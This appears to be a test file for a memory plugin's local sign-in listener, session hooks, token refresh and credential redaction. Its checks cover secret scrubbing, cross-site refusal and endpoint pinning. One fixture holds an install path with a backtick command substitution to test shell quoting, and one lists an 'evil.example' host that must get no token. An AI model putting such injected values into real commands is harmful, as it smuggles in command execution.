		expect(listeners).toHaveLength(0);

		const status = JSON.parse(((await client.callTool({ name: "memory_status", arguments: {} })).content as any)[0].text);
		expect(status).toMatchObject({ connection: "authentication_required", capture: false, login_url: expect.stringMatching(/^http:\/\/127\.0\.0\.1:\d+\/login\/[\w-]{43}$/),
			request: { nonce: expect.any(String) } });
		expect(status.login).toContain(status.login_url);
		expect(status.login).toContain("ssh -L");
		expect(status.login).toContain("node '/opt/loom plugin/dist/cli.js' login");
		expect(status.login).toContain("2 minutes");
		expect(status.login).not.toContain("state=");

		const refused = await client.callTool({ name: "memory_search", arguments: { query: "anything" } });
		expect(refused.isError).toBe(true);
		expect((refused.content as any)[0].text).toContain(status.login_url);
		expect(((await client.callTool({ name: "list_graphs", arguments: {} })).content as any)[0].text).toContain(status.login_url);

		const start = await connectionHook({ hook_event_name: "SessionStart" }, home, { launch });
		expect(start.systemMessage).toContain(`Loom memory is off until you sign in: ${status.login_url}`);
		const context = (start.hookSpecificOutput as any).additionalContext as string;
		expect(context).toContain(status.login_url); expect(context).toContain("connect_collector");
		expect(JSON.stringify(start)).not.toContain("private_key");
		expect(JSON.stringify(start)).not.toContain("state=");
		expect((await connectionHook({ hook_event_name: "UserPromptSubmit" }, home, { launch })).systemMessage).toBeUndefined();
		expect(listeners).toHaveLength(1);

		// complete_connection takes exactly one of its inputs, and a callback address.
		expect((await client.callTool({ name: "complete_connection", arguments: { encrypted: "x", callback_url: "y" } })).isError).toBe(true);
		const callback = await callbackFor(status.login_url);
		const done = await client.callTool({ name: "complete_connection", arguments: { callback_url: callback } });
		expect(done.isError).toBeUndefined();
		expect(JSON.parse((done.content as any)[0].text)).toMatchObject({ connected: true, graph: "personal" });
		expect(await listeners[0]).toBe("signed_in");
		const after = JSON.parse(((await client.callTool({ name: "memory_status", arguments: {} })).content as any)[0].text);
		expect(after).toMatchObject({ connection: "connected", account: USER_ID });
		expect(JSON.stringify(after)).not.toContain((await readConfig(home)).token);
	});

	it("falls back to the host's MCP login when no listener can start", async () => {
		const home = await mkdtemp(join(tmpdir(), "loom-login-")); cleanup.push(() => rm(home, { recursive: true, force: true }));
		const hook = await connectionHook({ hook_event_name: "SessionStart" }, home);
		expect(hook.systemMessage).toBeUndefined();
		expect((hook.hookSpecificOutput as any).additionalContext).toContain("/mcp");
	});

	it("keeps a reconnecting session's orientation and adds the sign-in to it", () => {
		const merged = mergeHookOutput(
			{ systemMessage: "Loom → personal", hookSpecificOutput: { hookEventName: "SessionStart", additionalContext: "orientation" } },
			{ systemMessage: "Loom memory is off until you sign in: http://x", hookSpecificOutput: { hookEventName: "SessionStart", additionalContext: "sign in" } });
		expect(merged).toEqual({ systemMessage: "Loom → personal\nLoom memory is off until you sign in: http://x",
			hookSpecificOutput: { hookEventName: "SessionStart", additionalContext: "orientation\nsign in" } });
	});

	it.each([false, true])("finishes a pasted callback through the listener a fresh one took over from (fresh one stopped: %s)", async (stopFresh) => {
		const stop = new AbortController();
		const { home, launch, listeners } = await setup({ stop: stop.signal });
		// Takes new flows for 1.6 s; the flows it started live on for 8.4 s.
		const retiring = runLoginListener(home, { maxLifetimeMs: 10_000, flowTtlMs: 7_000, codeTtlMs: 1_400 });
		let file: { port: number; key: string; cliKey: string; id: string } | undefined;
		while (!file) { await new Promise(resolve => setTimeout(resolve, 20)); try { file = JSON.parse(await readFile(join(home, LOGIN_FILE), "utf8")); } catch { /* not yet */ } }
		const callback = await callbackFor(`http://127.0.0.1:${file.port}/login/${file.key}`);
		expect(new URL(callback).pathname).toBe("/callback");
		// Wait, by the listener's own clock, until it stops taking new flows.
		const { acceptsUntil } = await (await fetch(`http://127.0.0.1:${file.port}/status`)).json() as { acceptsUntil: number };
		await new Promise(resolve => setTimeout(resolve, Math.max(0, acceptsUntil - Date.now()) + 50));
		const fresh = (await loginLink(home, { launch }))!;
		expect(fresh.port).not.toBe(file.port);
		const current = JSON.parse(await readFile(join(home, LOGIN_FILE), "utf8"));
		expect(current.retiring).toMatchObject({ port: file.port, id: file.id });
		// The old keys left login.json but stay scrubbed.
		const retired = JSON.parse(await readFile(join(home, "retired-credentials.json"), "utf8")) as Array<{ value: string; kind?: string }>;
		expect(retired.filter(entry => entry.kind === "login").map(entry => entry.value)).toEqual(expect.arrayContaining([file.key, file.cliKey]));
		if (stopFresh) {
			// The fresh listener goes first: login.json names the retiring one again.
			stop.abort();
			expect(await listeners[0]).toBe("expired");
			expect(JSON.parse(await readFile(join(home, LOGIN_FILE), "utf8")).id).toBe(file.id);
		}
		await finishLoginFromUrl(home, callback);
		expect((await readConfig(home)).userId).toBe(USER_ID);
		expect(await retiring).toBe("signed_in");
		if (!stopFresh) expect(await listeners[0]).toBe("connected");
	}, 30_000);

	it("checks the listener's deadline again after waiting for Loom to register it", async () => {
		const slow: typeof fetch = async (input, init) => {
			if (String(input).endsWith("/oauth/register")) await new Promise(resolve => setTimeout(resolve, 800));
			return fetch(input, init);
		};
		const { home, fake, launch } = await setup({ fetcher: slow, maxLifetimeMs: 3_000, flowTtlMs: 2_500, codeTtlMs: 0 });
		const link = (await loginLink(home, { launch }))!;
		const page = await browse(link.url, { redirect: "manual" });
		expect(page.status).toBe(410);
		expect(fake.registrations).toHaveLength(1);
	});

	it("keeps answering a tab left open when /mcp connects first, without spending its code", async () => {
		const { home, fake, launch, listeners } = await setup();
		const link = (await loginLink(home, { launch }))!;
		const { key, cliKey } = JSON.parse(await readFile(join(home, LOGIN_FILE), "utf8"));
		const callback = await callbackFor(link.url);
		await enroll(home, { access_token: await sign(), refresh_token: "via-mcp", expires_in: 3600, scope: "memory:read memory:write" }, USER_ID, fetch, fake.url);
		await new Promise(resolve => setTimeout(resolve, 700));
		// Still up for the open tab: new visits are told it is done, the tab gets its page.
		const visit = await browse(link.url, { redirect: "manual" });
		expect(visit.status).toBe(200);
		expect(await visit.text()).toContain("already signed in");
		await expect(directLoginLink(home)).rejects.toThrow("already signed in");
		const page = await browse(callback);
		expect(page.status).toBe(200);
		expect(decodeURIComponent(page.headers.get("x-loom-login")!)).toBe(ALREADY_CONNECTED);
		expect(fake.tokenRequests).toHaveLength(0);
		expect(await listeners[0]).toBe("connected");
		expect((await readConfig(home)).oauth?.refreshToken).toBe("via-mcp");
		// login.json is gone, and its keys are still scrubbed from later captures.
		expect(existsSync(join(home, LOGIN_FILE))).toBe(false);
		const out = credentialRedactor(home, await readConfig(home)).json(JSON.stringify({ tool_result: `${key} ${cliKey}` }));
		expect(out).not.toContain(key); expect(out).not.toContain(cliKey);
	});

	it("tells a person whose click came from another site to paste the link, and names the CLI command", async () => {
		const { home, launch } = await setup({ cliPath: "/opt/loom plugin/dist/cli.js" });
		const link = (await loginLink(home, { launch }))!;
		const path = new URL(link.url).pathname;
		const refused = await rawPage(link.port, path, { "sec-fetch-mode": "navigate", "sec-fetch-site": "cross-site" });
		expect(refused.status).toBe(403);
		expect(refused.body).toContain("paste it into your browser&#39;s address bar");
		const plain = await rawPage(link.port, path, {});
		expect(plain.status).toBe(200);
		expect(plain.body).toContain("node &#39;/opt/loom plugin/dist/cli.js&#39; login");
		const guidance = loginGuidance(link, "/opt/loom plugin/dist/cli.js");
		expect(guidance).toContain("node '/opt/loom plugin/dist/cli.js' login");
		expect(guidance).toContain("the command's own output is what counts");
	});

	it("reports a saved enrollment as saved even when its cleanup fails", async () => {
		const { home, fake } = await setup();
		// connection.json cannot be removed (a directory with content).
		await mkdir(join(home, "connection.json", "inner"), { recursive: true });
		await enroll(home, { access_token: await sign(), refresh_token: "saved", expires_in: 3600, scope: "memory:read memory:write" }, USER_ID, fetch, fake.url);
		expect((await readConfig(home)).oauth?.refreshToken).toBe("saved");
	});

	it("scrubs sign-in addresses written with JSON unicode escapes", () => {
		const redactor = new Redactor([]);
		for (const variant of [
			"http:\\u002f\\u002f127.0.0.1\\u003a41234\\u002fcallback\\u003fcode=SECRETCODE1234\\u0026state=SECRETSTATE5678",
			"http:\\u002F\\u002Flocalhost:41234\\u002Fcallback?code=SECRETCODE1234",
			"https:\\u002f\\u002fapi.neuradex.ai\\u002foauth\\u002fauthorize\\u003fstate=SECRETSTATE5678",
		]) {
			for (const out of [redactor.text(variant), redactor.json(JSON.stringify({ text: variant, nested: JSON.stringify({ text: variant }) }))]) {
				expect(out).not.toContain("SECRETCODE"); expect(out).not.toContain("SECRETSTATE");
			}
		}
		const key = "B".repeat(43);
		expect(redactor.text(`http:\\u002f\\u002f127.0.0.1\\u003a5555\\u002flogin\\u002f${key}`)).not.toContain(key);
	});

	it("cleans up and retires its secrets when stopped by a signal", async () => {
		const stop = new AbortController();
		const { home, launch, listeners } = await setup({ stop: stop.signal });
		await loginLink(home, { launch });
		const { key, cliKey } = JSON.parse(await readFile(join(home, LOGIN_FILE), "utf8"));
		stop.abort();
		expect(await listeners[0]).toBe("expired");
		expect(existsSync(join(home, LOGIN_FILE))).toBe(false);
		const retired = JSON.parse(await readFile(join(home, "retired-credentials.json"), "utf8")) as Array<{ value: string }>;
		expect(retired.map(entry => entry.value)).toEqual(expect.arrayContaining([key, cliKey]));
		// When the keys cannot be retired, login.json stays as their record for the redactor.
		const stopAgain = new AbortController();
		const other = await setup({ stop: stopAgain.signal });
		await mkdir(join(other.home, "retired-credentials.json", "blocked"), { recursive: true });
		await loginLink(other.home, { launch: other.launch });
		const kept = JSON.parse(await readFile(join(other.home, LOGIN_FILE), "utf8"));
		stopAgain.abort();
		expect(await other.listeners[0]).toBe("expired");
		expect(JSON.parse(await readFile(join(other.home, LOGIN_FILE), "utf8")).key).toBe(kept.key);
		const out = credentialRedactor(other.home, { token: "legacy-static-token", url: "https://x.example", capture: true, recall: true, batchEvents: 100, batchBytes: 524288, flushMs: 10000, maxQueueBytes: 1073741824, segmentIdleMs: 60000, segmentMaxMs: 300000 })
			.text(`${kept.key} ${kept.cliKey}`);
		expect(out).not.toContain(kept.key); expect(out).not.toContain(kept.cliKey);
	});

	it("scrubs login keys written by another process at once, and a padded callback query whole", async () => {
		const home = await mkdtemp(join(tmpdir(), "loom-login-")); cleanup.push(() => rm(home, { recursive: true, force: true }));
		const config = { token: "legacy-static-token", url: "https://x.example", capture: true, recall: true, batchEvents: 100, batchBytes: 524288, flushMs: 10000, maxQueueBytes: 1073741824, segmentIdleMs: 60000, segmentMaxMs: 300000 };
		const now = Date.now();
		credentialRedactor(home, config, now);
		const key = "K".repeat(40) + "abc", cliKey = "C".repeat(40) + "xyz";
		await writeFile(join(home, LOGIN_FILE), JSON.stringify({ key, cliKey }));
		// Within the one-second recheck window of the cached redactor.
		const out = credentialRedactor(home, config, now + 10).text(`${key} ${cliKey}`);
		expect(out).not.toContain(key); expect(out).not.toContain(cliKey);
		const padded = `http://127.0.0.1:41234/callback?pad=${"p".repeat(9_000)}&code=SECRETCODE1234&state=SECRETSTATE5678 done`;
		const scrubbed = new Redactor([]).text(padded);
		expect(scrubbed).not.toContain("SECRETCODE"); expect(scrubbed).not.toContain("SECRETSTATE");
		expect(scrubbed).toBe("http://127.0.0.1:41234/callback?[REDACTED] done");
	});

	it("still exchanges a code issued just before Loom's authorization request expired, within the code's own lifetime", async () => {
		const { home, fake, launch, listeners } = await setup({ flowTtlMs: 300, codeTtlMs: 1_500 });
		const link = (await loginLink(home, { launch }))!;
		const callback = await callbackFor(link.url);
		// Past the request lifetime, within the code's.
		await new Promise(resolve => setTimeout(resolve, 700));
		const page = await browse(callback);
		expect(page.status).toBe(200);
		expect(page.headers.get("x-loom-login")).toBe("signed_in");
		expect(fake.tokenRequests).toHaveLength(1);
		expect(await listeners[0]).toBe("signed_in");
	});

	it("reports complete_connection as connected once the credential is saved, even when local capture cannot start", async () => {
		const { home, launch } = await setup();
		const runtime = createRuntime(home, fetch, { launch }); cleanup.push(() => runtime.close());
		const [a, b] = InMemoryTransport.createLinkedPair(); const client = new Client({ name: "host", version: "1" });
		await runtime.server.connect(a); await client.connect(b); cleanup.push(() => client.close());
		await loginLink(home, { launch });
		const callback = await callbackFor((await directLoginLink(home)).url);
		const base = vi.spyOn(runtime.routing, "base").mockRejectedValue(new Error("database is locked"));
		const logged = vi.spyOn(console, "error").mockImplementation(() => {});
		cleanup.push(() => { base.mockRestore(); logged.mockRestore(); });
		const result = await client.callTool({ name: "complete_connection", arguments: { callback_url: callback } });
		expect(result.isError).toBeFalsy();
		const body = JSON.parse((result.content as any)[0].text);
		expect(body).toMatchObject({ connected: true, note: expect.stringContaining("retried automatically") });
		expect(logged).toHaveBeenCalled();
		expect(JSON.stringify(logged.mock.calls)).not.toContain("database is locked");
		expect((await readConfig(home)).userId).toBe(USER_ID);
		// Sent again: already connected, not "no login is waiting", and a true no-op that
		// leaves delivery backoff and the usage retry alone.
		base.mockRestore();
		const store = await runtime.routing.base();
		const backoff = { retryAt: Date.now() + 60_000, failures: 3, lastSuccess: 7 };
		store.set("delivery", backoff); store.set("usageRetryAt", 12345);
		const again = await client.callTool({ name: "complete_connection", arguments: { callback_url: callback } });
		expect(again.isError).toBeFalsy();
		expect(JSON.parse((again.content as any)[0].text)).toMatchObject({ connected: true, note: expect.stringContaining("already connected") });
		expect(store.get("delivery", {})).toEqual(backoff);
		expect(store.get("usageRetryAt", 0)).toBe(12345);
	});

	it("keeps a replaced listener's keys in login.json when they cannot be retired", async () => {
		const stop = new AbortController();
		const { home, launch, listeners } = await setup({ stop: stop.signal });
		// A stale record of a listener that is gone, whose keys must stay scrubbed.
		const stale = { pid: process.pid, port: 1024, id: "S".repeat(32), key: "k".repeat(43), cliKey: "c".repeat(43), expiresAt: Date.now() + 60_000 };
		await writeFile(join(home, LOGIN_FILE), JSON.stringify(stale));
		await mkdir(join(home, "retired-credentials.json", "blocked"), { recursive: true });
		await loginLink(home, { launch });
		const current = JSON.parse(await readFile(join(home, LOGIN_FILE), "utf8"));
		expect(current.id).not.toBe(stale.id);
		expect(current.unretired).toEqual([stale.key, stale.cliKey]);
		const config = { token: "legacy-static-token", url: "https://x.example", capture: true, recall: true, batchEvents: 100, batchBytes: 524288, flushMs: 10000, maxQueueBytes: 1073741824, segmentIdleMs: 60000, segmentMaxMs: 300000 };
		const out = credentialRedactor(home, config).text(`${stale.key} ${stale.cliKey}`);
		expect(out).not.toContain(stale.key); expect(out).not.toContain(stale.cliKey);
		// Once the retired list works again, they go there with the listener's own keys.
		await rm(join(home, "retired-credentials.json"), { recursive: true });
		stop.abort();
		expect(await listeners[0]).toBe("expired");
		const retired = (JSON.parse(await readFile(join(home, "retired-credentials.json"), "utf8")) as Array<{ value: string }>).map(entry => entry.value);
		expect(retired).toEqual(expect.arrayContaining([stale.key, stale.cliKey, current.key, current.cliKey]));
	});

	it("names the listener that issued the direct link, and quotes the install path for the shell", async () => {
		const { home, launch } = await setup({ cliPath: "/opt/$HOME/`id`/it's/cli.js" });
		const link = (await loginLink(home, { launch }))!;
		const direct = await directLoginLink(home);
		expect(direct.port).toBe(link.port);
		expect(direct.local.url).toBe(link.url);
		expect(shellQuote("/opt/$HOME/`id`/it's/cli.js")).toBe(`'/opt/$HOME/\`id\`/it'\\''s/cli.js'`);
		expect(loginGuidance(link, "/opt/$HOME/`id`/it's/cli.js")).toContain(`node '/opt/$HOME/\`id\`/it'\\''s/cli.js' login`);
		const page = await rawPage(link.port, new URL(link.url).pathname, {});
		expect(page.body).toContain("node &#39;/opt/$HOME/`id`/it&#39;\\&#39;&#39;s/cli.js&#39; login");
	});

	it("keeps every replaced listener's keys redacted when replacements pile up behind a blocked retired list", async () => {
		const stop = new AbortController();
		const { home, launch, listeners } = await setup({ stop: stop.signal });
		const keyOf = (i: number, c: string) => `${c}${String(i).padStart(3, "0")}`.padEnd(43, c);
		// Eighteen earlier keys already carried in login.json, and a stale listener record.
		const carried = Array.from({ length: 18 }, (_, i) => keyOf(i, "u"));
		const stale = { pid: process.pid, port: 1024, id: "S".repeat(32), key: keyOf(0, "k"), cliKey: keyOf(0, "c"), expiresAt: Date.now() + 60_000, unretired: carried };
		await writeFile(join(home, LOGIN_FILE), JSON.stringify(stale));
		await mkdir(join(home, "retired-credentials.json", "blocked"), { recursive: true });
		await loginLink(home, { launch });
		const current = JSON.parse(await readFile(join(home, LOGIN_FILE), "utf8"));
		expect(current.unretired).toEqual([stale.key, stale.cliKey, ...carried]);
		// The retired list recovers, already holding many older login secrets.
		await rm(join(home, "retired-credentials.json"), { recursive: true });
		const older = Array.from({ length: 40 }, (_, i) => ({ value: keyOf(i, "o"), retiredAt: Date.now() - 1_000, kind: "login" }));
		await writeFile(join(home, "retired-credentials.json"), JSON.stringify(older));
		stop.abort();
		expect(await listeners[0]).toBe("expired");
		expect(existsSync(join(home, LOGIN_FILE))).toBe(false);
		const every = [current.key, current.cliKey, stale.key, stale.cliKey, ...carried, ...older.map(entry => entry.value)];
		const retired = (JSON.parse(await readFile(join(home, "retired-credentials.json"), "utf8")) as Array<{ value: string }>).map(entry => entry.value);
		expect(retired).toEqual(expect.arrayContaining(every));
		const config = { token: "legacy-static-token", url: "https://x.example", capture: true, recall: true, batchEvents: 100, batchBytes: 524288, flushMs: 10000, maxQueueBytes: 1073741824, segmentIdleMs: 60000, segmentMaxMs: 300000 };
		const out = credentialRedactor(home, config).text(every.join(" "));
		for (const value of every) expect(out).not.toContain(value);
	});

	it("never cuts the keys it is retiring, even at the bound", async () => {
		const home = await mkdtemp(join(tmpdir(), "loom-login-")); cleanup.push(() => rm(home, { recursive: true, force: true }));
		const keyOf = (i: number, c: string) => `${c}${String(i).padStart(5, "0")}`.padEnd(43, c);
		const giving = Array.from({ length: 1026 }, (_, i) => keyOf(i, "g"));
		await writeFile(join(home, "retired-credentials.json"), JSON.stringify([{ value: "credential-retired-earlier", retiredAt: Date.now(), kind: undefined },
			...Array.from({ length: 50 }, (_, i) => ({ value: keyOf(i, "o"), retiredAt: Date.now() - 1_000, kind: "login" }))]));
		await retireLoginKeys(home, giving);
		const retired = (JSON.parse(await readFile(join(home, "retired-credentials.json"), "utf8")) as Array<{ value: string }>).map(entry => entry.value);
		expect(retired).toEqual(expect.arrayContaining([...giving, "credential-retired-earlier"]));
	});

	it("keeps waiting for a listener that is still starting, instead of giving up after two seconds", async () => {
		const { home, listeners } = await setup();
		const slowStart = (pid: boolean) => () => {
			// A cold start: the process is up, but publishes its link only after 3 seconds.
			const child = spawn(process.execPath, ["-e", "setTimeout(() => {}, 6000)"], { stdio: "ignore" });
			cleanup.push(() => child.kill());
			setTimeout(() => listeners.push(runLoginListener(home)), 3_000);
			return pid ? child.pid : undefined;
		};
		// Without the new process's pid the wait ends early, as before.
		const began = Date.now();
		expect(await loginLink(home, { launch: slowStart(false), waitMs: 8_000 })).toBeUndefined();
		expect(Date.now() - began).toBeLessThan(3_000);
		await new Promise(resolve => setTimeout(resolve, 1_500));
		await rm(join(home, LOGIN_FILE), { force: true }); await Promise.allSettled(listeners.splice(0));
		const link = await loginLink(home, { launch: slowStart(true), waitMs: 8_000 });
		expect(link?.url).toMatch(/^http:\/\/127\.0\.0\.1:\d+\/login\//);
	}, 20_000);

	it("shows the link on the first prompt when session start could not, once per session and link", async () => {
		const { home, launch } = await setup();
		const start = await connectionHook({ hook_event_name: "SessionStart", session_id: "s1" }, home, { launch: () => undefined, loginWaitMs: 300 });
		expect(start.systemMessage).toBeUndefined();
		const first = await connectionHook({ hook_event_name: "UserPromptSubmit", session_id: "s1" }, home, { launch });
		expect(first.systemMessage).toMatch(/^Loom memory is off until you sign in: http:\/\/127\.0\.0\.1:\d+\/login\//);
		expect(first.systemMessage).toContain("/mcp");
		expect((await connectionHook({ hook_event_name: "UserPromptSubmit", session_id: "s1" }, home, { launch })).systemMessage).toBeUndefined();
		expect((await connectionHook({ hook_event_name: "UserPromptSubmit", session_id: "s2" }, home, { launch })).systemMessage).toBeDefined();
		// A later SessionStart of the same session (a resume) does not repeat a link it showed.
		expect((await connectionHook({ hook_event_name: "SessionStart", session_id: "s1" }, home, { launch })).systemMessage).toBeUndefined();
		// The record keeps no part of the link's secret.
		const key = new URL(String(first.systemMessage).match(/sign in: (\S+)/)![1]!).pathname.split("/")[2]!;
		const records = await readdir(join(home, "login-notice"));
		expect(records.length).toBeGreaterThan(0);
		for (const name of records) expect(name + await readFile(join(home, "login-notice", name), "utf8")).not.toContain(key);
	});

	it("keeps a not-signed-in hook within its deadline while another process holds the auth lock", async () => {
		const { home, launch } = await setup();
		await mkdir(join(home, "auth.lock"));
		const began = Date.now();
		const output = await connectionHook({ hook_event_name: "SessionStart", session_id: "s" }, home, { launch, loginWaitMs: 8_000, deadline: Date.now() + 4_000 });
		expect(Date.now() - began).toBeLessThan(4_500);
		const context = (output.hookSpecificOutput as any).additionalContext as string;
		expect(context).toContain("the request memory_status returns");
		expect(context).not.toContain("Request:");
		await rm(join(home, "auth.lock"), { recursive: true });
		// The listener it started gets the lock now; let it publish before cleanup.
		for (let i = 0; i < 100 && !existsSync(join(home, LOGIN_FILE)); i++) await new Promise(resolve => setTimeout(resolve, 50));
	});

	it.each(["SessionStart", "UserPromptSubmit"])("shows a link once to concurrent %s hooks of one session", async event => {
		const { home, launch } = await setup();
		await loginLink(home, { launch });
		const outputs = await Promise.all(Array.from({ length: 8 }, () => connectionHook({ hook_event_name: event, session_id: "same" }, home, { launch })));
		expect(outputs.filter(output => output.systemMessage)).toHaveLength(1);
	});

	it("records concurrent sessions' notices without losing any", async () => {
		const { home, launch } = await setup();
		await loginLink(home, { launch });
		const sessions = Array.from({ length: 12 }, (_, i) => `s${i}`);
		const first = await Promise.all(sessions.map(session => connectionHook({ hook_event_name: "UserPromptSubmit", session_id: session }, home, { launch })));
		expect(first.every(output => output.systemMessage)).toBe(true);
		const again = await Promise.all(sessions.map(session => connectionHook({ hook_event_name: "UserPromptSubmit", session_id: session }, home, { launch })));
		expect(again.filter(output => output.systemMessage)).toHaveLength(0);
	});

	describe("the remote loom server's headersHelper", () => {
		/** A signed-in home whose token expires in `expiresIn`, and an in-process stand-in
		 * for the detached refresher with its pending work. */
		const signedIn = async (expiresIn = 3_600_000) => {
			const { home, fake } = await setup();
			const refreshToken = `refresh-${randomUUID()}`; fake.refreshTokens.add(refreshToken);
			const token = `${await sign()}.${randomUUID().slice(0, 8)}`;
			await saveConfig({ token, userId: USER_ID, url: fake.url, oauth: { refreshToken, expiresAt: Date.now() + expiresIn } }, home);
			const pending: Array<Promise<void>> = [];
			const refresh = (rejected?: string) => { pending.push(refreshForHelper(home, rejected).catch(() => {})); };
			cleanup.push(() => Promise.all(pending));
			return { home, fake, token, refreshToken, refresh, pending, endpoint: `${fake.url}/mcp` };
		};

		it("hands out an accepted token, only for the exact registered endpoint", async () => {
			const { home, token, refresh, endpoint } = await signedIn();
			expect(await mcpHeaders(home, endpoint, { refresh })).toEqual({ Authorization: `Bearer ${token}` });
			expect(await mcpHeaders(home, `${endpoint}/`, { refresh })).toEqual({ Authorization: `Bearer ${token}` });
			for (const other of [undefined, `${endpoint}//`, `${endpoint}/x`, `${endpoint}?x=1`, endpoint.replace("/mcp", "//mcp"), endpoint.toUpperCase(), "https://evil.example/mcp"]) {
				expect(await mcpHeaders(home, other, { refresh })).toEqual({});
			}
		});

		it("never refreshes in its own process: a token near expiry is refreshed by the background refresher first", async () => {
			const { home, fake, token, refreshToken, refresh, endpoint } = await signedIn(30_000);
			expect(await mcpHeaders(home, endpoint)).toEqual({}); // no refresher: no header
			expect(fake.tokenRequests).toHaveLength(0);
			const headers = await mcpHeaders(home, endpoint, { refresh });
			const saved = await readConfig(home);
			expect(saved.token).not.toBe(token);
			expect(saved.oauth?.refreshToken).not.toBe(refreshToken);
			expect(headers).toEqual({ Authorization: `Bearer ${saved.token}` });
		});

		it("answers {} within its budget when the refresh answer is slow, and the refresh still saves the rotated token", async () => {
			const { home, fake, refreshToken, refresh, pending, endpoint } = await signedIn(30_000);
			fake.slowRefreshBodyMs = MCP_HEADERS_BUDGET_MS + 500;
			const began = Date.now();
			expect(await mcpHeaders(home, endpoint, { refresh })).toEqual({});
			expect(Date.now() - began).toBeLessThan(7_000);
			await Promise.all(pending);
			const saved = await readConfig(home);
			expect(saved.oauth?.refreshToken).not.toBe(refreshToken);
			expect(fake.refreshTokens.has(saved.oauth!.refreshToken)).toBe(true);
			expect(saved.oauth?.needsReconnect).toBeUndefined();
			// The next call hands out the refreshed token.
			expect(await mcpHeaders(home, endpoint, { refresh })).toEqual({ Authorization: `Bearer ${saved.token}` });
		}, 20_000);

		it("refreshes a token Loom rejects before its expiry, and hands out the fresh one", async () => {
			const { home, fake, token, refresh, endpoint } = await signedIn();
			fake.rejected.add(token);
			const headers = await mcpHeaders(home, endpoint, { refresh });
			const saved = await readConfig(home);
			expect(saved.token).not.toBe(token);
			expect(headers).toEqual({ Authorization: `Bearer ${saved.token}` });
		});

		it("asks for a new sign-in when even a fresh token is rejected, and a browser sign-in may then replace it", async () => {
			const { home, fake, refresh, endpoint } = await signedIn();
			fake.rejectAll = true;
			expect(await mcpHeaders(home, endpoint, { refresh })).toEqual({});
			expect((await readConfig(home)).oauth?.needsReconnect).toBe(true);
			const requests = fake.tokenRequests.length;
			expect(await mcpHeaders(home, endpoint, { refresh })).toEqual({});
			expect(fake.tokenRequests).toHaveLength(requests);
			fake.rejectAll = false;
			await enroll(home, { access_token: await sign(), refresh_token: "after-relogin", expires_in: 3600, scope: "memory:read memory:write" }, USER_ID, fetch, fake.url);
			expect((await readConfig(home)).oauth).toMatchObject({ refreshToken: "after-relogin" });
		});

		it("treats a slow or failing endpoint and a failing refresh as unknown: {} and nothing marked", async () => {
			const { home, fake, token, refresh, pending, endpoint } = await signedIn();
			fake.mcpDelayMs = 3_000;
			let began = Date.now();
			expect(await mcpHeaders(home, endpoint, { refresh })).toEqual({});
			expect(Date.now() - began).toBeLessThan(2_500);
			fake.mcpDelayMs = 0; fake.mcpStatus = 503;
			expect(await mcpHeaders(home, endpoint, { refresh })).toEqual({});
			fake.mcpStatus = 0; fake.rejected.add(token); fake.refreshStatus = 503;
			began = Date.now();
			expect(await mcpHeaders(home, endpoint, { refresh })).toEqual({});
			expect(Date.now() - began).toBeLessThan(7_000);
			await Promise.all(pending);
			const saved = await readConfig(home);
			expect(saved.token).toBe(token);
			expect(saved.oauth?.needsReconnect).toBeUndefined();
		}, 20_000);

		it("stays within its budget while another process holds the auth lock", async () => {
			const { home, refresh, endpoint } = await signedIn(30_000);
			await mkdir(join(home, "auth.lock"));
			const began = Date.now();
			expect(await mcpHeaders(home, endpoint, { refresh })).toEqual({});
			expect(Date.now() - began).toBeLessThan(7_000);
			await rm(join(home, "auth.lock"), { recursive: true });
		}, 20_000);
	});
});
